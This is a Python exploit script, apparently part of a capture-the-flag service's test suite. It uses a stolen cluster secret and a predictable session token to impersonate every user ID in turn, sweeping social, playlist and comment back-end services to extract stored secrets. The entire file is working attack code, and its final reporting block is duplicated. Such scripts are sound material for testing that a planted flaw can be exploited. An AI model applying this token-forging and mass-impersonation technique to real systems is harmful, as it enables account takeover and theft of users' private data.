#!/usr/bin/env python3
"""v1 exploit: steal EVERY flag present (not just a self-made victim).

The v1 logic bug (predictable token + truncated session key) lets the attacker
impersonate ANY user that currently has a live Redis session. So we sweep uid
1..MAXUID over the RCE tunnel and read every store:

  * SOCIAL  GET_PROFILE(uid)            -> profiles.about      (flag3)
  * PLAYLIST LIST_PLAYLISTS(uid)        -> playlist ids
             VIEW_PLAYLIST(id, tok)     -> description         (flag1)
                                          + comments          (flag2)

Everything matching r"[A-Z0-9]{31}=" is reported.

Usage:
  RADIO_HOST=127.0.0.1 RADIO_PORT=18081 python3 tests/exploits/run_v1_all.py
"""
import os, sys, socket, struct, re, subprocess
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import front_inprocess as R

HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
PORT = int(os.environ.get("RADIO_PORT", "8080"))
MAXUID = int(os.environ.get("MAXUID", "256"))
FLAG_RE = re.compile(rb"[A-Z0-9]{31}=")


def _recvn(s, n):
    b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed")
        b += c
    return b


def _rpc(t, sid, op, payload):
    t.sB.sendall(R.rpc_frame(t.secret, sid, op, payload, rid=1))
    hdr = _recvn(t.sB, 56)
    n = struct.unpack("<I", hdr[12:16])[0]
    return _recvn(t.sB, n) if n else b""


def _svc_ip(version, svc):
    names = subprocess.check_output(["docker", "ps", "--format", "{{.Names}}"]).decode().split()
    name = [n for n in names if n.endswith("-v%d-%s-1" % (version, svc))][0]
    return R.auth_ip(name)


def _tok(uid):
    return ("%016x" % uid + "0" * 20).encode()


def main():
    t = R.Tunnel(HOST, PORT)
    print("[*] stolen cluster_secret: %s" % t.secret.decode())
    found = set()

    social = _svc_ip(1, "social")
    playlist = _svc_ip(1, "playlist")
    comment = _svc_ip(1, "comment")

    # --- SOCIAL pass: profiles.about (flag3) -----------------------------
    t.connect(social, 9002)
    for uid in range(1, MAXUID + 1):
        try:
            resp = _rpc(t, 2, 7, struct.pack("<QQ36s", uid, uid, _tok(uid)))
        except Exception:
            break
        if resp and resp[0] == 0:
            found |= set(FLAG_RE.findall(resp[1:1 + 512]))
    t.close_target()

    # --- PLAYLIST pass: description (flag1) + collect (owner,playlist) ---
    pairs = []
    t.connect(playlist, 9003)
    for uid in range(1, MAXUID + 1):
        try:
            lp = _rpc(t, 3, 4, struct.pack("<Q", uid))          # LIST_PLAYLISTS(uid)
        except Exception:
            break
        if not lp or lp[0] != 0:
            continue
        count = lp[1]
        ids = struct.unpack("<%dQ" % count, lp[2:2 + 8 * count])
        for pid in ids:
            try:
                vp = _rpc(t, 3, 3, struct.pack("<QQ36s", uid, pid, _tok(uid)))
            except Exception:
                break
            if vp and vp[0] == 0:
                found |= set(FLAG_RE.findall(vp))
            pairs.append((uid, pid))
    t.close_target()

    # --- COMMENT pass: comments.body (flag2) -----------------------------
    t.connect(comment, 9004)
    for uid, pid in pairs:
        try:
            lc = _rpc(t, 4, 2, struct.pack("<QQ36s", uid, pid, _tok(uid)))
        except Exception:
            break
        if lc and lc[0] == 0:
            found |= set(FLAG_RE.findall(lc))

    print("[+] flags found (%d):" % len(found))
    for f in sorted(found):
        print("    %s" % f.decode())
    assert found, "no flags recovered"

    print("[+] flags found (%d):" % len(found))
    for f in sorted(found):
        print("    %s" % f.decode())
    assert found, "no flags recovered"


if __name__ == "__main__":
    main()
